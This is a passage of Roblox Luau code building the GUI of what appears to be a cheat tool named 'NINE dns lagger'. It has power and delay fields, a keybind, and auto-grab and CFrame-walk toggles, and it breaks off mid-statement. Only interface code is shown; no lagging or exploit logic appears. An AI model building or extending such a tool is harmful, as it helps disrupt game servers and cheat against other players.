	local entry = { frame = frame, panel = panel, inner = inner, glyph = glyphLbl, label = textLbl, border = border, cap = cap, key = opts.key, stamp = os.clock(), closing = false, dwell = opts.dwell }
	if entry.dwell == nil then entry.dwell = (tone == "alarm") and ALARM_DWELL or TOAST_DWELL end
	table.insert(liveToasts, 1, entry)
	hit.MouseButton1Click:Connect(function() closeToast(entry) end)
	spring(inner, "bouncy", { Position = UDim2.new(0, 0, 0, 0) })
	return entry
end
task.spawn(function()
	while screenGui and screenGui.Parent do
		local now = os.clock()
		for i = #liveToasts, 1, -1 do
			local e = liveToasts[i]
			if e.dwell and not e.closing and (now - e.stamp) >= e.dwell then closeToast(e) end
		end
		task.wait(0.1)
	end
end)

----------------------------------------------------------------------
-- 8 · card (OG slab, FIBER surface, no gloss)
----------------------------------------------------------------------

local cardShadow = make("Frame", {
	Name = "CardShadow",
	AnchorPoint = Vector2.new(0.5, 0.5),
	Position = UDim2.new(0.5, 0, 0.5, 6),
	Size = UDim2.new(0, CARD_W + 8, 0, 408),
	BackgroundColor3 = L.shadow,
	BackgroundTransparency = 0.45,
	ZIndex = 1,
	Parent = screenGui,
})
corner(cardShadow, R_CARD + 2)

local card = make("Frame", { Name = "Card", AnchorPoint = Vector2.new(0.5, 0.5), Position = UDim2.new(0.5, 0, 0.5, 0), Size = UDim2.new(0, CARD_W, 0, 400), BackgroundColor3 = L.card, BackgroundTransparency = 0.02, ClipsDescendants = true, ZIndex = 2, Parent = screenGui })
surface(card, R_CARD, L.bg2, L.card, L.cardStroke, 0.08)
local uiScale = scaleOf(card, 1)

-- keep shadow glued to card
local function syncCardShadow()
	cardShadow.Position = card.Position + UDim2.fromOffset(0, 6)
	cardShadow.Size = UDim2.new(0, card.Size.X.Offset + 8, 0, card.Size.Y.Offset + 8)
	cardShadow.Visible = card.Visible
end
card:GetPropertyChangedSignal("Position"):Connect(syncCardShadow)
card:GetPropertyChangedSignal("Size"):Connect(syncCardShadow)

-- header
local header = make("Frame", { Name = "Header", Size = UDim2.new(1, 0, 0, HEADER_H), BackgroundTransparency = 1, ZIndex = 2, Parent = card })
make("TextLabel", { Position = UDim2.new(0, 0, 0, 15), Size = UDim2.new(1, 0, 0, 26), BackgroundTransparency = 1, Text = "NINE", TextColor3 = L.text, TextSize = 24, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 3, Parent = header, _font = FONT.display })
make("TextLabel", { Position = UDim2.new(0, 0, 0, 41), Size = UDim2.new(1, 0, 0, 14), BackgroundTransparency = 1, Text = "dns lagger", TextColor3 = L.textDim, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Center, ZIndex = 3, Parent = header, _font = FONT.med })

local function chipLabel(btn, text)
	return make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = text, TextColor3 = L.textDim, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = btn, _font = FONT.bold })
end
local function headerChip(xOffset, w, label)
	local b = make("TextButton", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, xOffset, 0, 34), Size = UDim2.new(0, w, 0, 30), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 4, Parent = header })
	surface(b, R_CTRL, L.ctrlHi, L.ctrl, L.hair, 0.4)
	if label and label ~= "" then chipLabel(b, label) end
	pressFeedback(b, scaleOf(b), { hover = 1.06 })
	return b
end
local minBtn = headerChip(-PADDING, 30, "")
mark(make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ZIndex = 6, Parent = minBtn }), "minus", 13, L.textDim, 6)
local streamBtn = make("TextButton", { AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, PADDING, 0, 34), Size = UDim2.new(0, 62, 0, 30), BackgroundColor3 = L.ctrl, Text = "", ZIndex = 4, Parent = header })
surface(streamBtn, R_CTRL, L.ctrlHi, L.ctrl, L.hair, 0.4)
local streamLabel = chipLabel(streamBtn, "STREAM")
pressFeedback(streamBtn, scaleOf(streamBtn), { hover = 1.06 })
local streamBtnSt = streamBtn:FindFirstChildWhichIsA("UIStroke")

-- body
local body = make("Frame", { Name = "Body", Position = UDim2.new(0, 0, 0, HEADER_H), Size = UDim2.new(1, 0, 1, -HEADER_H), BackgroundTransparency = 1, ZIndex = 2, Parent = card })
make("UIPadding", { PaddingTop = UDim.new(0, 2), PaddingBottom = UDim.new(0, PADDING), PaddingLeft = UDim.new(0, PADDING), PaddingRight = UDim.new(0, PADDING), Parent = body })
local bodyLayout = make("UIListLayout", { FillDirection = Enum.FillDirection.Vertical, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, GAP), Parent = body })

local function sectionLabel(text, order)
	return make("TextLabel", { Size = UDim2.new(1, 0, 0, SEC_H), BackgroundTransparency = 1, Text = text, TextColor3 = L.textDim, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Left, LayoutOrder = order, ZIndex = 3, Parent = body, _font = FONT.heavy })
end

----------------------------------------------------------------------
-- 9 · components
----------------------------------------------------------------------

local function fieldWell(parent, props)
	local w = make("Frame", { BackgroundColor3 = L.field, ZIndex = (props.z or 4), Parent = parent, Size = props.size, Position = props.pos })
	corner(w, R_FIELD)
	local st = stroke(w, L.fieldStroke, 0, 1)
	local box = make("TextBox", { Position = UDim2.new(0, 10, 0, 0), Size = UDim2.new(1, -(16 + (props.unitW or 0)), 1, 0), BackgroundTransparency = 1, Text = "", PlaceholderText = props.placeholder or "", TextColor3 = L.text, PlaceholderColor3 = L.textMuted, TextSize = props.textSize or 14, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, ClearTextOnFocus = false, ZIndex = (props.z or 4) + 2, Parent = w, _font = props.mono and FONT.numBold or FONT.bold })
	if props.unit then
		make("TextLabel", { AnchorPoint = Vector2.new(1, 0), Position = UDim2.new(1, -10, 0, 0), Size = UDim2.new(0, props.unitW or 14, 1, 0), BackgroundTransparency = 1, Text = props.unit, TextColor3 = L.textMuted, TextSize = 11, TextXAlignment = Enum.TextXAlignment.Right, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = (props.z or 4) + 2, Parent = w, _font = FONT.bold })
	end
	box.Focused:Connect(function() strokeTo(st, L.accent, 0, "snappy") end)
	box.FocusLost:Connect(function() strokeTo(st, L.fieldStroke, 0, "snappy") end)
	return { frame = w, box = box, stroke = st }
end

-- flat switch row: label left, 36x20 switch right. returns { set = fn(on, animate) }
local function switchRow(parent, yOffset, labelText, initial, onClick)
	local row = make("Frame", { Position = UDim2.new(0, 0, 0, yOffset), Size = UDim2.new(1, 0, 0, 34), BackgroundTransparency = 1, ZIndex = 4, Parent = parent })
	local hit = make("TextButton", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "", ZIndex = 4, Parent = row })
	local lbl = make("TextLabel", { Position = UDim2.new(0, 2, 0, 0), Size = UDim2.new(1, -(SW_W + 12), 1, 0), BackgroundTransparency = 1, Text = labelText, TextColor3 = L.text, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Left, TextYAlignment = Enum.TextYAlignment.Center, TextTruncate = Enum.TextTruncate.AtEnd, ZIndex = 5, Parent = row, _font = FONT.med })
	local sw = make("TextButton", { AnchorPoint = Vector2.new(1, 0.5), Position = UDim2.new(1, -2, 0.5, 0), Size = UDim2.fromOffset(SW_W, SW_H), BackgroundColor3 = L.track, Text = "", ZIndex = 5, Parent = row })
	corner(sw, R_FULL)
	local knob = make("Frame", { Name = "Knob", AnchorPoint = Vector2.new(0, 0.5), Position = UDim2.new(0, 2, 0.5, 0), Size = UDim2.fromOffset(KNOB_D, KNOB_D), BackgroundColor3 = L.knobOff, Active = false, ZIndex = 6, Parent = sw })
	corner(knob, R_FULL)
	local swScale = scaleOf(sw)
	local state = initial == true
	local function render(animate)
		local swGoal = { BackgroundColor3 = state and L.accent or L.track }
		local knobGoal = { Position = state and UDim2.new(1, -(KNOB_D + 2), 0.5, 0) or UDim2.new(0, 2, 0.5, 0), BackgroundColor3 = state and L.knobOn or L.knobOff }
		lbl.TextColor3 = state and L.text or L.textDim
		if animate then spring(sw, "snappy", swGoal) spring(knob, "bouncy", knobGoal)
		else cancelSpring(sw) cancelSpring(knob) sw.BackgroundColor3 = swGoal.BackgroundColor3 knob.Position = knobGoal.Position knob.BackgroundColor3 = knobGoal.BackgroundColor3 end
	end
	local ready = false
	local function set(on, animate) state = on == true render(ready and animate ~= false) ready = true end
	set(state, false)
	local function flip() set(not state, true) if onClick then onClick(state) end end
	sw.MouseButton1Click:Connect(flip)
	hit.MouseButton1Click:Connect(flip)
	pressFeedback(sw, swScale, { hover = 1.06, press = 0.9, release = "bouncy" })
	return { set = set, row = row }
end

local function stepPill(parent, kind, layoutOrder)
	local b = make("TextButton", { Size = UDim2.new(1/4, -6, 1, 0), BackgroundColor3 = L.ctrl, Text = "", LayoutOrder = layoutOrder, ZIndex = 4, Parent = parent })
	surface(b, R_FIELD, L.ctrlHi, L.ctrl, L.hair, 0.4)
	mark(make("Frame", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, ZIndex = 6, Parent = b }), kind, 20, L.text, 6)
	pressFeedback(b, scaleOf(b), { hover = 1.05 })
	return b
end

local function button(parent, text, size, pos, layoutOrder, primary)
	local b = make("TextButton", { Size = size, Position = pos, LayoutOrder = layoutOrder, BackgroundColor3 = primary and L.accent or L.ctrl, Text = "", ZIndex = 4, Parent = parent })
	corner(b, R_FIELD)
	if primary then
		grad(b, L.accent, L.accentDeep, 90)
		stroke(b, Color3.fromRGB(180, 220, 255), 0.35, 1.5)
	else
		surface(b, R_FIELD, L.ctrlHi, L.ctrl, L.hair, 0.3)
	end
	make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = text, TextColor3 = primary and L.white or L.text, TextSize = 13, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 6, Parent = b, _font = FONT.bold })
	pressFeedback(b, scaleOf(b), { hover = 1.04, press = 0.94 })
	return b
end

----------------------------------------------------------------------
-- 10 · POWER / DELAY  (orders 3,4)
----------------------------------------------------------------------

sectionLabel("POWER  /  DELAY", 3)
local verContainer = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = 4, ZIndex = 3, Parent = body })
local powerPill = fieldWell(verContainer, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0, 0, 0, 0), placeholder = "power", unit = "M", unitW = 14, mono = true })
local delayPill = fieldWell(verContainer, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0.5, 4, 0, 0), placeholder = "delay", unit = "S", unitW = 14, mono = true })
local powerBox, customBox = powerPill.box, delayPill.box
local miniLogo, miniLogoLabel  -- forward
local carryBox, carryPowerBox  -- forward (created in AUTO SWITCH)

local function parseDelay(s, fallback)
	local v = tonumber(s)
	if not v then return fallback, false end
	return math.clamp(v, DELAY_MIN, DELAY_MAX), true
end
local function parsePowerM(s, fallback)
	local m = tonumber((tostring(s):gsub("%s*[Mm]$", "")))
	if not m or m <= 0 then return fallback, false end
	return math.clamp(math.floor(m * 1000000 + 0.5), POWER_MIN, POWER_MAX), true
end
local function updateVersionUI() if miniLogoLabel then miniLogoLabel.Text = Engine.carry and "C" or "DNS" end end
local function applyActive()
	if Engine.carry then Engine.delay, Engine.power = Engine.carryDelay, Engine.carryPower
	else Engine.delay, Engine.power = Engine.custom, Engine.customPower end
	updateVersionUI()
end

----------------------------------------------------------------------
-- 11 · ACTIVATE KEYBIND  (orders 5,6)
----------------------------------------------------------------------

sectionLabel("ACTIVATE KEYBIND", 5)
local keyRow = make("TextButton", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundColor3 = L.field, Text = "", LayoutOrder = 6, ZIndex = 3, Parent = body })
corner(keyRow, R_FIELD)
local keyRowSt = stroke(keyRow, L.fieldStroke, 0, 1)
pressFeedback(keyRow, scaleOf(keyRow), { hover = 1.01, press = 0.985 })
local keyVal = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "RightShift", TextColor3 = L.text, TextSize = 14, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 4, Parent = keyRow, _font = FONT.num })

----------------------------------------------------------------------
-- 12 · UI SCALE  (orders 7,8)
----------------------------------------------------------------------

sectionLabel("UI SCALE", 7)
local scaleRow = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = 8, ZIndex = 3, Parent = body })
make("UIListLayout", { FillDirection = Enum.FillDirection.Horizontal, SortOrder = Enum.SortOrder.LayoutOrder, Padding = UDim.new(0, 8), Parent = scaleRow })
local scaleMinus = stepPill(scaleRow, "minus", 1)
local scaleValFrame = make("Frame", { Size = UDim2.new(1/2, -6, 1, 0), BackgroundColor3 = L.field, LayoutOrder = 2, ZIndex = 4, Parent = scaleRow })
corner(scaleValFrame, R_FIELD)
stroke(scaleValFrame, L.fieldStroke, 0, 1)
local scaleValLbl = make("TextLabel", { Size = UDim2.fromScale(1, 1), BackgroundTransparency = 1, Text = "100%", TextColor3 = L.text, TextSize = 14, TextXAlignment = Enum.TextXAlignment.Center, TextYAlignment = Enum.TextYAlignment.Center, ZIndex = 5, Parent = scaleValFrame, _font = FONT.num })
local scalePlus = stepPill(scaleRow, "plus", 3)

----------------------------------------------------------------------
-- 13 · AUTO SWITCH ON CARRY  (orders 9,10)
----------------------------------------------------------------------

sectionLabel("AUTO SWITCH ON CARRY", 9)
local autoContainer = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, LayoutOrder = 10, ZIndex = 3, Parent = body })
local autoRowBox = make("Frame", { Size = UDim2.new(1, 0, 0, ROW_H), BackgroundColor3 = L.bg, BackgroundTransparency = 0.15, ZIndex = 3, Parent = autoContainer })
surface(autoRowBox, R_FIELD, L.bg2, L.bg, L.hair, 0.5)
make("UIPadding", { PaddingLeft = UDim.new(0, 10), PaddingRight = UDim.new(0, 10), Parent = autoRowBox })
local autoToggle   -- forward (switch)
local carryRow = make("Frame", { Position = UDim2.new(0, 0, 0, 44), Size = UDim2.new(1, 0, 0, ROW_H), BackgroundTransparency = 1, Visible = false, ZIndex = 3, Parent = autoContainer })
local carryDelayPill = fieldWell(carryRow, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0, 0, 0, 0), placeholder = "carry delay", unit = "S", unitW = 14, textSize = 13, mono = true })
local carryPowerPill = fieldWell(carryRow, { size = UDim2.new(0.5, -4, 1, 0), pos = UDim2.new(0.5, 4, 0, 0), placeholder = "carry size", unit = "M", unitW = 14, textSize = 13, mono = true })
carryBox, carryPowerBox = carryDelayPill.box, carryPowerPill.box

----------------------------------------------------------------------
-- 14 · AUTOMATION  (orders 11,12) — Auto grab + CFrame walk
----------------------------------------------------------------------

sectionLabel("AUTOMATION", 11)
local autoMationBox = make("Frame", { Size = UDim2.new(1, 0, 0, 34 + 34), BackgroundColor3 = L.bg, BackgroundTransparency = 0.15, LayoutOrder = 12, ZIndex = 3, Parent = body })
surface(autoMationBox, R_FIELD, L.bg2, L.bg, L.hair, 0.5)
make("UIPadding", { PaddingLeft = UDim.new(0, 10), PaddingRight = UDim.new(0, 10), Parent = autoMationBox })
local grabToggle, walkToggle   -- forward

----------------------------------------------------------------------
-- 15 · SET CODE  (orders 13,14,15)
----------------------------------------------------------------------

sectionLabel("SET CODE", 13)
local codeField = fieldWell(body, { size = UDim2.new(1, 0, 0, ROW_H), pos = UDim2.new(0, 0, 0, 0), placeholder = "NINEDNS:…:ENDNINEDNS", textSize = 12, mono = true })
codeField.frame.LayoutOrder
... (Tiempo restante: 43 KB)